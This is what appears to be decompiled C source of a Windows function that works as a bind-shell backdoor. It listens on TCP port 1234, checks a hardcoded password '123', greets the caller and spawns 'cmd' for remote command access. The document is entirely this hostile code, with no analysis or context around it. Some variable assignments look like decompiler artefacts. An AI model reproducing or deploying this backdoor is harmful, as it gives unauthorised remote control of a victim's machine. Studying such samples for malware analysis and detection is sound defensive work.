void VM_1()
{
    unsigned int *v1;  // [bp-0x310]
    unsigned int *v2;  // [bp-0x2ec]
    unsigned int v3;  // [bp-0x2cc]
    void* v4;  // [bp-0x2c4]
    void* v5;  // [bp-0x2c0]
    unsigned int v6;  // [bp-0x2a0]
    unsigned short v7;  // [bp-0x29c]
    void* v8;  // [bp-0x298]
    unsigned int v9;  // [bp-0x294]
    unsigned int v10;  // [bp-0x290]
    unsigned int v11;  // [bp-0x28c]
    char v12;  // [bp-0x284]
    unsigned short v13;  // [bp-0x274]
    unsigned short v14;  // [bp-0x272]
    unsigned int v15;  // [bp-0x270]
    char v16;  // [bp-0x264]
    char v17;  // [bp-0xd4]
    unsigned int *v19;  // eax
    unsigned int *v20;  // esi
    unsigned int v21;  // eax
    unsigned int v22;  // eax
    unsigned int *v23;  // eax
    unsigned int *v24;  // esi
    unsigned int v25;  // eax

    WSAStartup(514, &v16);
    v19 = WSASocketA(2, 1, 6, NULL, 0, 0);
    v13 = 2;
    v20 = v19;
    (unsigned short)v21 = htons(1234);
    v14 = v21;
    v22 = htonl(0);
    v15 = v22;
    bind(v20, &v13, 16);
    listen(v20, 1);
    v23 = accept(v20, &v13, NULL);
    v24 = v23;
    memset(&v17, NULL, 0xc8);
    recv(v24, &v17, 200, 0);
    v25 = strcmp(&v17, "123");
    v2 = v24;
    if (v25)
    {
        v1 = v2;
        send(v1, "Invalid Password", 16, 0);
        closesocket(v1);
    }
    else
    {
        send(v24, "Hai there! =)", 13, 0);
        v3 = 68;
        v7 = 0;
        v11 = 2;
        v10 = 2;
        v9 = 2;
        v6 = 257;
        v5 = 0;
        v4 = 0;
        v8 = 0;
        CreateProcessA(NULL, "cmd", NULL, NULL, 1, 0, NULL, NULL, &v3, &v12);
    }
    return;
}
